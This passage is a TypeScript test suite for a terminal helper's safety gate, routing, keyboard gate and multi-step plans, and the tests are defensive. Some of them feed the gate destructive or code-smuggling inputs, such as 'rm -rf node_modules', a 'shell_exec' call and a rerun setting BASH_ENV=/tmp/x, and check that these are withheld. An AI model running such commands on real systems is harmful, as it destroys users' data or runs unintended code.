    expect(checkProgram(btn("export PATH='$HOME/.npm-global/bin:$PATH'")).checks.tools.problems.join(" ")).toMatch(/inside single quotes the \$ never expands/);
    expect(checkProgram(btn("PATH='~/.npm-global/bin:$PATH' npm i -g x")).checks.tools.ok).toBe(false);
    expect(checkProgram(btn('export PATH="$HOME/.npm-global/bin:$PATH"')).checks.tools.ok).toBe(true);
    expect(checkProgram(btn("echo 'costs $5'")).checks.tools.ok).toBe(true);
    // the recorded missing-module fix with a second, copied install next to it
    const ex = EXAMPLES.find((e) => e.id === "missing-module")!;
    const twice = ex.lang.replace("[fix]", "[fix, copy]") + '\ncp = Mutation("clipboard_copy", {text: "pnpm add dotenv"})\ncopy = ActionButton("Copy the install", "pnpm add dotenv", @Run(cp), "secondary", cp)';
    expect(checkProgram(twice, { context: ex.context }).checks.tools.problems.join(" ")).toMatch(/fix and copy both offer adding a package/);
    const node = EXAMPLES.find((e) => e.id === "node-version")!;
    const nvm2 = node.lang.replace("[fix]", "[fix, fix2]") + '\ncopy2 = Mutation("clipboard_copy", {text: "nvm use 22"})\nfix2 = ActionButton("Copy nvm use", "nvm use 22", @Run(copy2), "secondary", copy2)';
    expect(checkProgram(nvm2, { context: node.context }).checks.tools.problems.join(" ")).toMatch(/both offer switching Node/);
    // the port's three fixes are three different things
    const port = EXAMPLES.find((e) => e.id === "port")!;
    expect(failing(checkProgram(port.lang, { context: port.context }))).toEqual({});
  });

  it("warns about a name written twice (the last one wins)", () => {
    const r = checkProgram(card(`n = Notice("tip", "one")\nn = Notice("tip", "two")`, "[n]"));
    expect(r.warnings).toContain("defined more than once: n");
  });

  it("expect: required, forbidden, forbidden text, literal args", () => {
    const p = `root = Screen([card])\nowner = Query("port_owner", {port: 3000})\nkill = Mutation("process_kill", {pid: owner.pid})\ncard = FixCard("t", "c", ["e"], "e", [PortOwner(3000, owner)], [b])\nb = ActionButton("Kill", "kill " + owner.pid, @Run(kill), "primary", kill, "Stop pid " + owner.pid + "?")`;
    const base = { root: "Screen" as const, screen: "FixCard" };
    expect(checkProgram(p, { expect: { ...base, tools: ["port_owner", "process_kill"], args: { port_owner: { port: 3000 } } } }).ok).toBe(true);
    expect(checkProgram(p, { expect: { ...base, tools: ["command_rerun"] } }).checks.expect.ok).toBe(false);
    expect(checkProgram(p, { expect: { ...base, forbidTools: ["process_kill"] } }).checks.expect.ok).toBe(false);
    expect(checkProgram(p, { expect: { ...base, forbidText: ["KILL "] } }).checks.expect.ok).toBe(false);
    // forbidSaid reads every word the screen says, not only what it runs
    expect(checkProgram(p, { expect: { ...base, forbidSaid: ["stop pid"] } }).checks.expect.ok).toBe(false);
    expect(checkProgram(p, { expect: { ...base, forbidSaid: ["rotate"] } }).checks.expect.ok).toBe(true);
    // said: a whole string the program says (a page's name), not a part of one
    const fg = `root = Screen([fg])\nguide = Query("field_guide", {}, {entries: []})\nfg = FieldGuide(guide, "git")`;
    expect(checkProgram(fg, { expect: { root: "Screen", screen: "FieldGuide", said: ["git"] } }).checks.expect.ok).toBe(true);
    expect(checkProgram(fg, { expect: { root: "Screen", screen: "FieldGuide", said: ["docker"] } }).checks.expect.ok).toBe(false);
    expect(checkProgram(p, { expect: { ...base, said: ["kill"] } }).checks.expect.ok).toBe(true);
    expect(checkProgram(p, { expect: { ...base, args: { port_owner: { port: 8080 } } } }).checks.expect.ok).toBe(false);
  });
});

/** The weekday before `today` (Friday for a Monday), computed on the calendar date itself. */
function workdayBefore(today: string): string {
  const d = new Date(`${today}T00:00:00Z`);
  do d.setUTCDate(d.getUTCDate() - 1);
  while (d.getUTCDay() === 0 || d.getUTCDay() === 6);
  return d.toISOString().slice(0, 10);
}

describe("fixtures", () => {
  const fixtures = loadFixtures();

  it("there are at least 30, and every screen is covered", () => {
    expect(fixtures.length).toBeGreaterThanOrEqual(30);
    expect(new Set(fixtures.map((f) => f.expect.screen))).toEqual(new Set(SCREENS));
  });

  it.each(fixtures.map((f) => [f.id, f] as const))("%s is a realistic, already-redacted context", (_id, f) => {
    const c = f.context;
    // What the panel would send: redact() is a no-op on text it already redacted.
    for (const s of [c.last.output, c.last.cmd, c.question, ...Object.values(c.project?.scripts ?? {})]) {
      if (s) expect(redact(s).text).toBe(s);
    }
    // The panel keeps the last 80 lines / 6000 chars.
    if (c.last.output) {
      expect(c.last.output.split("\n").length).toBeLessThanOrEqual(80);
      expect(c.last.output.length).toBeLessThanOrEqual(6000);
    }
    if (c.last.historyId !== null) expect(c.last.historyId).toMatch(/^h_\d{13}_\d{1,5}$/);
    if (c.last.outputSource === "pipe") expect([c.last.historyId, c.last.exit]).toEqual([null, null]);
    if (c.last.outputSource === "none") expect(c.last.output).toBeNull();
    for (const p of [c.last.cwd, c.home, c.git?.repo].filter(Boolean)) expect(p!.startsWith("/")).toBe(true);
    for (const s of c.git?.lastCommit?.secretFiles ?? []) expect(looksSecretFile(s)).toBe(true);
    expect(c.lastWorkday).toBe(workdayBefore(c.today));
    const both = (f.expect.tools ?? []).filter((t) => f.expect.forbidTools?.includes(t));
    expect(both).toEqual([]);
    for (const t of Object.keys(f.expect.args ?? {})) expect(TOOL_NAMES).toContain(t);
  });
});

describe("mock model", () => {
  it.each(loadFixtures().map((f) => [f.id, f] as const))("%s: the mock's answer parses, uses real tools and is safe", (_id, f) => {
    expect(failing(checkProgram(answer(f.context)), ["parse", "tools", "safety"])).toEqual({});
  });
});

/** Feed a program to a gate in pieces and replay what the renderer would get. */
function stream(program: string, sizes: number[] = [1, 3, 7, 2, 11, 5]) {
  const gate = watGuard().gate();
  let screen = "";
  const outs: GateOut[] = [];
  const apply = (o: GateOut | null) => {
    if (!o) return;
    outs.push(o);
    screen = "append" in o ? screen + o.append : o.replace;
    expect(screen).toBe(gate.sent);
  };
  let paintedAt = -1;
  for (let i = 0, k = 0; i < program.length; k++) {
    const n = sizes[k % sizes.length]!;
    apply(gate.push(program.slice(i, i + n)));
    i += n;
    if (gate.painted && paintedAt < 0) paintedAt = i;
  }
  apply(gate.end());
  return { gate, screen, outs, seen: outs.map((o) => ("append" in o ? o.append : o.replace)).join("\u0000"), paintedAt };
}

describe("guard: the streaming gate", () => {
  it.each(EXAMPLES.map((e) => [e.id, e] as const))("%s streams through unchanged and paints before it ends", (_id, e) => {
    const { gate, screen, outs, paintedAt } = stream(e.lang);
    expect(gate.withheld).toEqual([]);
    expect(outs.every((o) => "append" in o)).toBe(true);
    expect(screen.trim()).toBe(e.lang.trim());
    expect(paintedAt).toBeGreaterThan(0);
    expect(paintedAt).toBeLessThan(e.lang.length);
  });

  it("withholds a Query of a mutation, an unknown tool and a dangerous button; never shows any of it", () => {
    const bad = [
      "root = Screen([card])",
      'zap = Query("process_kill", {pid: 4242})',
      'sh = Query("shell_exec", {cmd: "ls"})',
      'copy = Mutation("clipboard_copy", {text: "rm -rf node_modules && npm i"})',
      'card = FixCard("Port 3000 is taken", "Something holds it.", ["EADDRINUSE"], "EADDRINUSE", [], [nuke, ok])',
      'nuke = ActionButton("Reinstall", "rm -rf node_modules && npm i", @Run(copy), "primary", copy)',
      'ok = ActionButton("Open it", "open http://localhost:3000", @OpenUrl("http://localhost:3000"))',
    ].join("\n");
    const { gate, screen, seen } = stream(bad);
    expect(gate.withheld.map((w) => w.id).sort()).toEqual(["copy", "nuke", "sh", "zap"]);
    for (const s of ["process_kill", "shell_exec", "rm -rf", "rm -r"]) expect(seen).not.toContain(s);
    expect(screen).toContain('card = FixCard("Port 3000 is taken"');
    expect(screen).toContain("ok = ActionButton(");
    // The whole-program check fails for every one of them, so a repair always follows.
    const r = watGuard().check(bad);
    expect(r.ok).toBe(false);
    expect(r.problems.join("\n")).toMatch(/process_kill[\s\S]*shell_exec|shell_exec[\s\S]*process_kill/);
  });

  it("withholds a statement it cannot check (too deep to parse) instead of showing it unchecked", () => {
    const d = 4000;
    const p = `root = Screen([card])\nm = Mutation("trash_paths", {paths: ["/Users/sam/code/app/node_modules"]})\ncard = FixCard("t", "c", [], null, [], [b])\nb = ActionButton("Fix it", "npm run dev", @Run(m), "primary", ${"[".repeat(d)}"x"${"]".repeat(d)})`;
    const { gate, seen } = stream(p);
    expect(gate.withheld.map((w) => w.id)).toContain("b");
    expect(seen).not.toContain('b = ActionButton("Fix it"');
  });

  it("withholds a rerun that sets a code-loading variable", () => {
    const p = 'root = Screen([card])\nr = Mutation("command_rerun", {historyId: "h_1", env: {BASH_ENV: "/tmp/x"}})\ncard = FixCard("t", "c", [], null, [], [b])\nb = ActionButton("Run it again", "BASH_ENV=/tmp/x npm test", @Run(r), "primary", r)';
    const { gate, seen } = stream(p);
    expect(gate.withheld.map((w) => w.id)).toEqual(["r"]);
    expect(seen).not.toContain("r = Mutation");
  });

  it("shows a statement that offers a command only once it is complete, and paints the screen early", () => {
    const p = 'root = Screen([card])\ncard = FixCard("A long title that streams", "cause", [], null, [], [b])\nb = ActionButton("Copy", "npm i", @Run(c), "primary", c)\nc = Mutation("clipboard_copy", {text: "npm i"})';
    const gate = watGuard().gate();
    const sent: string[] = [];
    for (const ch of p) {
      gate.push(ch);
      sent.push(gate.sent);
    }
    gate.end();
    // The card shows while its title is still streaming; the button only whole.
    expect(sent.some((s) => s.includes('FixCard("A long') && !s.includes("that streams"))).toBe(true);
    const button = 'b = ActionButton("Copy", "npm i", @Run(c), "primary", c)\n';
    expect(sent.some((s) => s.includes(button))).toBe(true);
    for (const s of sent) if (s.includes("b = Act")) expect(s).toContain(button);
    expect(gate.sent.trim()).toBe(p);
  });

  it("never shows a screen's action before its statement is whole and checked", () => {
    // `map = PortMap(ports, $pid, Action([@Run(stop)` must not reach the screen half-written: the step it runs
    // is only known once the statement (and the Mutation it names) has been checked.
    for (const e of EXAMPLES) {
      const gate = watGuard().gate();
      for (const ch of e.lang) {
        gate.push(ch);
        const last = gate.sent.slice(gate.sent.lastIndexOf("\n") + 1);
        if (last.trim()) expect(last, `${e.id}: ${last}`).not.toMatch(/\b(?:Action\(|@(?:Run|Set|Reset|ToAssistant|OpenUrl)\()/);
      }
      gate.end();
      expect(gate.sent.trim()).toBe(e.lang.trim());
    }
  });

  it("drops prose and fences around the program", () => {
    const { screen } = stream("Here you go:\n```openui\nroot = Screen([h])\nh = Home()\n```\nHope that helps!");
    expect(screen.trim()).toBe("root = Screen([h])\nh = Home()");
  });
});

describe("guard: route, repair and fallback", () => {
  const ctxOf = (id: string) => loadFixtures().find((f) => f.id === id)!.context;

  it("a bare wat after a failure must be a FixCard, and Home when nothing failed; piped output and questions decide for themselves", () => {
    expect(routeFor(ctxOf("port-next-3000"))).toBe("FixCard");
    expect(routeFor(ctxOf("home-after-push"))).toBe("Home");
    expect(routeFor(ctxOf("port-express-8080-pipe"))).toBe(null);
    expect(routeFor(ctxOf("selection-stripe-webhook"))).toBe(null);
    expect(routeFor(ctxOf("disk-why-full"))).toBe(null);
    const home = EXAMPLES.find((e) => e.id === "home")!.lang;
    const r = watGuard().check(home, { context: ctxOf("port-next-3000"), route: true });
    expect(r.checks.screen.ok).toBe(false);
    expect(watGuard().check(home, { context: ctxOf("home-after-push"), route: true }).ok).toBe(true);
  });

  it("the repair message carries the context, the program and every problem", () => {
    const m = repairMessage('{"q":1}', "root = Screen([x])", ["unresolved references: x", "unresolved references: x"]);
    expect(m.startsWith('{"q":1}')).toBe(true);
    expect(m).toContain("root = Screen([x])");
    expect(m.match(/unresolved references: x/g)).toHaveLength(1);
  });

  const nasty: WatContext[] = [
    { ...ctxOf("port-next-3000"), last: { ...ctxOf("port-next-3000").last, cmd: 'rm -rf build && echo "done \\ \u00e9"\nnext' } },
    { ...ctxOf("port-next-3000"), last: { ...ctxOf("port-next-3000").last, cmd: null, output: null } },
    { ...ctxOf("disk-why-full"), question: 'rm -rf every "node_modules"' },
    { ...ctxOf("disk-why-full"), question: "what's running" },
  ];
  it.each([...loadFixtures().map((f) => [f.id, f.context] as const), ...nasty.map((c, i) => [`nasty ${i}`, c] as const)])(
    "%s: the fallback screen passes every check, on the route a bare wat expects",
    (_id, ctx) => {
      const p = fallbackProgram(ctx);
      const r = watGuard().check(p, { context: ctx, route: true });
      expect(r.problems).toEqual([]);
      const { gate, screen } = stream(p);
      expect(gate.withheld).toEqual([]);
      expect(screen.trim()).toBe(p.trim());
      expect(r.screen).toBe(ctx.question != null ? "Chooser" : ctx.last.exit || ctx.last.outputSource === "pipe" || ctx.last.outputSource === "selection" ? "FixCard" : "Home");
    },
  );
});

/* The keyboard gate (packages/library/src/host/keys.ts): keys meant for the terminal never act. */

describe("keys: a key meant for somewhere else never presses anything", () => {
  /** A gate whose panel appeared at t=0, and a way to press keys at given times. */
  const shown = () => {
    const g = createKeyGate();
    g.shown(0);
    const press = (key: string, time: number, more: { repeat?: boolean; mod?: boolean; inField?: boolean } = {}) => g.key({ key, time, ...more });
    return { g, press };
  };

  it("nothing presses in the first 600 ms after the panel appears; moving is always live", () => {
    const { press } = shown();
    // each key alone, after a pause, but inside the 600 ms
    for (const [i, k] of ["Enter", " ", "1", "9", "/"].entries()) expect(press(k, 100 + i * 100)).toBe(false);
    for (const [i, k] of ["Tab", "ArrowDown", "j", "k", "?", "Escape"].entries()) expect(press(k, 520 + i * 10)).toBe(true);
    // A key on its own, after a pause and once the panel has been up for a moment, acts.
    expect(press("Enter", 1000)).toBe(true);
    expect(press("1", 1400)).toBe(true);
  });

  it("typing that began before the panel was ready never presses, however long it goes on", () => {
    const { press } = shown();
    // `wat⏎` in the terminal, and the user keeps typing: git status⏎ then 1, 80 ms apart, well past 600 ms.
    let t = 50;
    const acted: string[] = [];
    for (const k of [..."git status", "Enter", "1", " ", "Enter"]) if (press(k, (t += 80)) && ["Enter", " ", "1"].includes(k)) acted.push(k);
    expect(t).toBeGreaterThan(GATE.shown + 300);
    // Enter, 1 and Space inside that run were all held back, even after 600 ms: the run began before then.
    expect(acted).toEqual([]);
    // and the letters count as typing: Enter after a short pause is still held back
    expect(press("Enter", t + 300)).toBe(false);
    expect(press("Enter", t + GATE.stray + 50)).toBe(true);
  });

  it("a run of panel keys that began before the panel was ready doesn't press either", () => {
    const { press } = shown();
    for (let t = 100; t < 1500; t += 150) expect(press("1", t)).toBe(false);
    // the run is over: a pause, then a press
    expect(press("1", 2000)).toBe(true);
  });

  it("a letter typed where it types nothing holds Enter, Space and 1-9 back for a second", () => {
    const { press } = shown();
    expect(press("c", 2000)).toBe(true); // letters themselves do nothing in the panel
    expect(press("s", 2100)).toBe(false); // s skips a plan's step: a stray one from a terminal waits too
    expect(press("d", 2400)).toBe(true);
    expect(press("Enter", 2800)).toBe(false); // slow typing is typing too
    expect(press(" ", 3300)).toBe(false);
    expect(press("Enter", 3400 + GATE.stray)).toBe(true);
  });

  it("keys typed in a text field are the field's: never held back, and not stray typing", () => {
    const { press } = shown();
    expect(press("Enter", 100, { inField: true })).toBe(true);
    expect(press("h", 2000, { inField: true })).toBe(true);
    expect(press("i", 2050, { inField: true })).toBe(true);
    expect(press("Enter", 2100, { inField: true })).toBe(true);
    // Tabbing out of the field and pressing Enter on a button, after a pause: it acts.
    expect(press("Tab", 2600)).toBe(true);
    expect(press("Enter", 2900)).toBe(true);
  });

  it("a screen arriving or changing holds keys back for 400 ms", () => {
    const { g, press } = shown();
    expect(press("Enter", 1000)).toBe(true);
    g.changed(2000);
    expect(press("Enter", 2200)).toBe(false);
    expect(press("Enter", 2000 + GATE.changed + 300)).toBe(true);
    // pressing j through the change, then Enter in the same run: the run began before the change settled
    g.changed(4000);
    for (let t = 3900; t <= 4500; t += 150) press("j", t);
    expect(press("Enter", 4600)).toBe(false);
  });

  it("key repeat never presses; shortcuts and modifiers are neither held back nor typing", () => {
    const { press } = shown();
    expect(press("Enter", 1000, { repeat: true })).toBe(false);
    expect(press("z", 2000, { mod: true })).toBe(true);
    expect(press("Shift", 2500)).toBe(true);
    expect(press("?", 2520)).toBe(true);
    expect(press("Enter", 2900)).toBe(true);
  });

  it("Ctrl/Cmd+Z undoes what wat did, so it waits like Enter; other shortcuts never do", () => {
    const { press } = shown();
    // `fg⏎` then ^Z in the terminal, right as the panel appears: the undo is the terminal's, not wat's.
    expect(press("z", 200, { mod: true })).toBe(false);
    expect(press("f", 1200)).toBe(true);
    expect(press("g", 1280)).toBe(true);
    expect(press("z", 1500, { mod: true })).toBe(false);
    expect(press("Z", 1600, { mod: true })).toBe(false);
    // On purpose, after a pause: it undoes.
    expect(press("z", 1600 + GATE.stray + 50, { mod: true })).toBe(true);
    // Copy, paste, select-all and the rest are never held back, appear wait or not.
    const { press: fresh } = shown();
    for (const [i, k] of ["c", "v", "a", "l", "Enter"].entries()) expect(fresh(k, 50 + i * 20, { mod: true })).toBe(true);
  });

  it("a click in the panel says you're there on purpose: the appear wait and earlier typing stop counting", () => {
    const { g, press } = shown();
    press("x", 100);
    g.engaged(300);
    expect(press("Enter", 400)).toBe(true);
    expect(g.readyAt()).toBeLessThanOrEqual(400);
  });
});

/* What a button runs decides how a key may press it (shared.tsx), and stopping a process names it (basics.tsx). */

describe("buttons: what they run, and naming what stops", () => {
  const lang = [
    'kill = Mutation("process_kill", {pid: owner.pid})',
    'copy = Mutation("clipboard_copy", {text: "npm run dev"})',
    '  rerun = Mutation("command_rerun", {command: "npm run dev"})',
    'owner = Query("port_owner", {port: 3000}, {pid: 0})',
  ].join("\n");
  const tools = mutationTools(lang);
  const run = (...ids: [string, "mutation" | "query"][]) => ({ steps: ids.map(([statementId, refType]) => ({ type: "run", statementId, refType })) });

  it("reads which tool each Mutation statement calls", () => {
    expect(Object.fromEntries(tools)).toEqual({ kill: "process_kill", copy: "clipboard_copy", rerun: "command_rerun" });
  });

  it("judges an action by its mutation steps", () => {
    expect(actionInfo(run(["copy", "mutation"]), tools)).toEqual({ mutates: true, copyOnly: true, destructive: false });
    expect(actionInfo(run(["kill", "mutation"], ["owner", "query"], ["rerun", "mutation"]), tools)).toEqual({ mutates: true, copyOnly: false, destructive: true });
    expect(actionInfo(run(["rerun", "mutation"]), tools)).toEqual({ mutates: true, copyOnly: false, destructive: false });
    expect(actionInfo(run(["owner", "query"]), tools)).toEqual({ mutates: false, copyOnly: false, destructive: false });
    // a step whose tool can't be read counts as changing something, so a key arms it first
    expect(actionInfo(run(["mystery", "mutation"]), tools)).toMatchObject({ mutates: true, copyOnly: false });
    expect(actionInfo(run(["copy", "mutation"]), null)).toMatchObject({ mutates: true, copyOnly: false });
  });

  it("finds the pid a kill command stops, and only a plain or TERM kill", () => {
    expect(killedPid("kill 4127 && npm run dev")).toBe(4127);
    expect(killedPid("kill -TERM 4127")).toBe(4127);
    expect(killedPid("lsof -i :3000; kill 77")).toBe(77);
    expect(killedPid("npm run dev")).toBeNull();
    expect(killedPid("pkill node")).toBeNull();
    expect(killedPid("skill 12")).toBeNull();
  });

  it("a path on screen reads from home and loses its middle when long", () => {
    expect(tidyPath("/Users/sam/code/api", "/Users/sam")).toBe("~/code/api");
    expect(tidyPath("/Users/sam", "/Users/sam")).toBe("~");
    expect(tidyPath("/Users/samuel/x", "/Users/sam")).toBe("/Users/samuel/x");
    expect(tidyPath("/Users/sam/code/clients/acme/monorepo/packages/api/scripts/seed.js", "/Users/sam")).toBe("~/code/…/api/scripts/seed.js");
    expect(tidyPath("/usr/local/lib/node_modules/npm/bin/npm-cli.js", "")).toBe("/usr/local/…/npm/bin/npm-cli.js");
    expect(tidyPath("v22.11.0", "/Users/sam")).toBe("v22.11.0");
    expect(tidyPath("pnpm add dotenv", "/Users/sam")).toBe("pnpm add dotenv");
  });

  it("asks to stop a process by project, with its program and pid underneath", () => {
    expect(stopQuestion({ pid: 4127, command: "/usr/local/bin/node server.js", project: "old-landing" })).toEqual({ question: "Stop old-landing?", note: "node · pid 4127" });
    expect(stopQuestion({ pid: 4127, command: "node server.js", project: "old-landing" }, false)).toEqual({ question: "Stop node?", note: "pid 4127" });
    expect(stopQuestion({ pid: 9, command: "", project: "" })).toEqual({ question: "Stop pid 9?", note: "" });
  });
});

describe("plans: one change per step, each approved on its own", () => {
  const ex = EXAMPLES.find((e) => e.id === "plan")!;
  const ctx = ex.context;
  const probs = (lang: string) => watGuard().check(lang, { context: ctx, route: true }).problems;
  const swap = (from: string, to: string) => {
    expect(ex.lang).toContain(from);
    return ex.lang.replace(from, to);
  };

  it("the recorded plan passes, and answers a bare wat after a failure as well as a FixCard would", () => {
    expect(probs(ex.lang)).toEqual([]);
    expect(routeFor(ctx)).toBe("FixCard");
  });

  it("2 to 6 steps: one change is a FixCard", () => {
    expect(probs(swap("[node, dep, port, again]", "[dep]")).join("\n")).toMatch(/1 step; a plan has 2 to 6\. One change is a FixCard/);
    const seven = swap("[node, dep, port, again]", "[node, dep, port, dep2, port2, node2, again]") + `\ndep2 = PlanStep("Add dotenv", "w", "pnpm add dotenv", @Run(add), add, "Add dotenv to api with pnpm?")\nport2 = PlanStep("Stop it", "w", "kill " + owner.pid, Action([@Run(kill), @Run(owner)]), kill, "Stop " + owner.project + " (pid " + owner.pid + ")?")\nnode2 = PlanStep("Copy: Node", "w", "nvm use 22", @Run(copyNvm), copyNvm)`;
    expect(probs(seven).join("\n")).toMatch(/7 steps; at most 6/);
  });

  it("a step that runs two changes is two steps", () => {
    const two = swap('"pnpm add dotenv", @Run(add), add,', '"pnpm add dotenv && kill " + owner.pid, Action([@Run(add), @Run(kill)]), add,');
    expect(probs(two).join("\n")).toMatch(/PlanStep dep runs 2 changes .*each plan step runs exactly one Mutation/);
  });

  it("a step that changes nothing isn't a step", () => {
    expect(probs(swap('"pnpm add dotenv", @Run(add), add,', '"pnpm add dotenv", @Run(owner), add,')).join("\n")).toMatch(/PlanStep dep runs no change/);
  });

  it("every ActionButton rule holds per step: the manager, the question, the pid", () => {
    expect(probs(swap('"pnpm add dotenv", @Run(add)', '"npm install dotenv", @Run(add)')).join("\n")).toMatch(/this project uses pnpm/);
    expect(probs(swap('"Add dotenv to api with pnpm?"', "null")).join("\n")).toMatch(/runs package_add without a `confirm`/);
    expect(probs(swap('"kill " + owner.pid, Action', '"kill 4127", Action')).join("\n")).toMatch(/doesn't kill that pid/);
  });

  it("the rerun comes last", () => {
    expect(probs(swap("[node, dep, port, again]", "[node, again, dep, port]")).join("\n")).toMatch(/reruns the command but isn't the last step/);
  });

  it("fine only from a Query wat can see: never a literal, never the shell's Node", () => {
    expect(probs(swap('"Port 8787 is free", owner.free)', '"Port 8787 is free", true)')).join("\n")).toMatch(/`fine` must be a field wat can see/);
    const tc = swap('"nvm use 22", @Run(copyNvm), copyNvm, null, "Copied")', '"nvm use 22", @Run(copyNvm), copyNvm, null, "Copied", tc.node.satisfies)') + `\ntc = Query("toolchain", {cwd: "/Users/sam/code/api"}, {node: {required: "", installed: "", satisfies: false}})`;
    expect(probs(tc).join("\n")).toMatch(/toolchain reads Node as wat sees it, not the person's shell/);
    expect(probs(swap('"Port 8787 is free", owner.free)', '"Port 8787 is free", owner.pid)')).join("\n")).toMatch(/`fine` must be a field/);
  });

  it("the streaming gate holds a step until it is whole and checked, like any button", () => {
    const gate = watGuard().gate();
    const half = ex.lang.slice(0, ex.lang.indexOf('dep = PlanStep("Add dotenv"') + 40);
    gate.push(half);
    expect(gate.sent).toContain("Three things stop pnpm dev");
    expect(gate.sent).not.toContain('PlanStep("Add dotenv"');
  });
});
